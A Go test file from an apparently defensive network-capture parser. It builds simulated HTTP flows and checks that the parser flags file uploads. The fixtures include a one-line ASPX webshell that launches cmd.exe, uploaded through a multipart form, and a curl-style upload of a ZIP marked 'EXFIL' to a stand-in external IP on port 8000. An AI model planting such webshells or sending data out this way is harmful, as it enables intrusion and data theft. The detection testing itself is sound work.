package netcapture

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestWave7_HTTPMultipartUploadEvents(t *testing.T) {
	type step = struct {
		fromClient bool
		dt         time.Duration
		payload    []byte
	}
	var all []frame

	// 1. Multipart ASPX webshell upload -> EventNetworkFileTransfer with full upload metadata + script_markers.
	aspxBoundary := "----WebKitFormBoundaryWave7"
	aspxPayload := []byte(`<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe"); %>`)
	aspxSum := sha256.Sum256(aspxPayload)
	aspxSHA := hex.EncodeToString(aspxSum[:])

	var mp1 bytes.Buffer
	fmt.Fprintf(&mp1, "--%s\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nbenign-field\r\n", aspxBoundary)
	fmt.Fprintf(&mp1, "--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"handler.aspx\"\r\nContent-Type: application/octet-stream\r\n\r\n", aspxBoundary)
	mp1.Write(aspxPayload)
	fmt.Fprintf(&mp1, "\r\n--%s--\r\n", aspxBoundary)

	req1 := append([]byte(fmt.Sprintf(
		"POST /webapp/upload.aspx HTTP/1.1\r\nHost: web.corp.example\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\n\r\n",
		aspxBoundary, mp1.Len(),
	)), mp1.Bytes()...)
	resp1 := []byte("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nok")
	all = append(all, makeTestTCPFlow("198.51.100.77", "10.0.10.25", 51234, 80, t0, []step{
		{true, 10 * time.Millisecond, req1},
		{false, 20 * time.Millisecond, resp1},
	})...)

	// 2. Multipart ZIP exfiltration via curl to raw IP:8000.
	zipBoundary := "------------------------curlBound7"
	zipPayload := append([]byte("PK\x03\x04\x14\x00\x00\x00\x08\x00"), bytes.Repeat([]byte("EXFIL"), 32)...)
	zipSum := sha256.Sum256(zipPayload)
	zipSHA := hex.EncodeToString(zipSum[:])

	var mp2 bytes.Buffer
	fmt.Fprintf(&mp2, "--%s\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"archive.zip\"\r\nContent-Type: application/zip\r\n\r\n", zipBoundary)
	mp2.Write(zipPayload)
	fmt.Fprintf(&mp2, "\r\n--%s--\r\n", zipBoundary)

	req2 := append([]byte(fmt.Sprintf(
		"POST /upload HTTP/1.1\r\nHost: 198.51.100.10:8000\r\nUser-Agent: curl/7.81.0\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\n\r\n",
		zipBoundary, mp2.Len(),
	)), mp2.Bytes()...)
	resp2 := []byte("HTTP/1.1 201 Created\r\nContent-Length: 2\r\n\r\nok")
	all = append(all, makeTestTCPFlow("10.0.20.14", "198.51.100.10", 54321, 8000, t0.Add(time.Second), []step{
		{true, 10 * time.Millisecond, req2},
		{false, 20 * time.Millisecond, resp2},
	})...)

	// 3. Regular text-only multipart form (no filename=) -> must NOT emit EventNetworkFileTransfer.
	txtBoundary := "----PlainFormOnly"
	var mp3 bytes.Buffer
	fmt.Fprintf(&mp3, "--%s\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nhello\r\n--%s--\r\n", txtBoundary, txtBoundary)
	req3 := append([]byte(fmt.Sprintf(
		"POST /submit HTTP/1.1\r\nHost: web.corp.example\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\n\r\n",
		txtBoundary, mp3.Len(),
	)), mp3.Bytes()...)
	all = append(all, makeTestTCPFlow("10.0.20.15", "10.0.10.25", 54322, 80, t0.Add(2*time.Second), []step{
		{true, 10 * time.Millisecond, req3},
		{false, 20 * time.Millisecond, resp1},
	})...)

	ev := parse(t, all)

	// Verify unique SourceReference across all emitted events.
	seenRef := map[string]bool{}
	for _, e := range ev {
		if seenRef[e.SourceReference] {
			t.Errorf("duplicate SourceReference %q", e.SourceReference)
		}
		seenRef[e.SourceReference] = true
	}

	xfers := ofType(ev, model.EventNetworkFileTransfer)
	if len(xfers) != 2 {
		t.Fatalf("got %d network_file_transfer events, want 2: %+v", len(xfers), xfers)
	}

	byFile := map[string]model.Event{}
	for _, x := range xfers {
		byFile[x.Extra["filename"]] = x
	}

	// Verify handler.aspx upload event.
	aspxEv, ok := byFile["handler.aspx"]
	if !ok {
		t.Fatalf("missing handler.aspx upload event: %+v", xfers)
	}
	if aspxEv.FilePath != "handler.aspx" ||
		aspxEv.NetworkSource != "198.51.100.77" ||
		aspxEv.NetworkDest != "10.0.10.25" ||
		aspxEv.NetworkDestPort != 80 ||
		aspxEv.Extra["transfer_direction"] != "upload" ||
		aspxEv.Extra["transfer_mechanism"] != "http_multipart" ||
		aspxEv.Extra["http_method"] != "POST" ||
		aspxEv.Extra["http_uri"] != "/webapp/upload.aspx" ||
		aspxEv.Extra["http_host"] != "web.corp.example" ||
		aspxEv.Extra["http_user_agent"] != "Mozilla/5.0" ||
		aspxEv.Extra["http_status"] != "200" ||
		aspxEv.Extra["content_type"] != "application/octet-stream" ||
		aspxEv.Extra["magic_type"] != "script_aspx" ||
		aspxEv.Extra["payload_size"] != fmt.Sprintf("%d", len(aspxPayload)) ||
		aspxEv.Extra["sha256"] != aspxSHA {
		t.Errorf("handler.aspx Extra mismatch: %+v", aspxEv.Extra)
	}
	markers := strings.Split(aspxEv.Extra["script_markers"], ",")
	hasCodeBlock, hasProcExec := false, false
	for _, m := range markers {
		if m == "asp_code_block" {
			hasCodeBlock = true
		}
		if m == "dotnet_process_exec" {
			hasProcExec = true
		}
	}
	if !hasCodeBlock || !hasProcExec {
		t.Errorf("handler.aspx script_markers=%q missing asp_code_block or dotnet_process_exec", aspxEv.Extra["script_markers"])
	}

	// Verify archive.zip upload event.
	zipEv, ok := byFile["archive.zip"]
	if !ok {
		t.Fatalf("missing archive.zip upload event: %+v", xfers)
	}
	if zipEv.FilePath != "archive.zip" ||
		zipEv.NetworkSource != "10.0.20.14" ||
		zipEv.NetworkDest != "198.51.100.10" ||
		zipEv.NetworkDestPort != 8000 ||
		zipEv.Extra["transfer_direction"] != "upload" ||
		zipEv.Extra["transfer_mechanism"] != "http_multipart" ||
		zipEv.Extra["http_method"] != "POST" ||
		zipEv.Extra["http_uri"] != "/upload" ||
		zipEv.Extra["http_host"] != "198.51.100.10:8000" ||
		zipEv.Extra["http_user_agent"] != "curl/7.81.0" ||
		zipEv.Extra["http_status"] != "201" ||
		zipEv.Extra["content_type"] != "application/zip" ||
		zipEv.Extra["magic_type"] != "zip" ||
		zipEv.Extra["payload_size"] != fmt.Sprintf("%d", len(zipPayload)) ||
		zipEv.Extra["sha256"] != zipSHA ||
		zipEv.Extra["script_markers"] != "" {
		t.Errorf("archive.zip Extra mismatch: %+v", zipEv.Extra)
	}
}
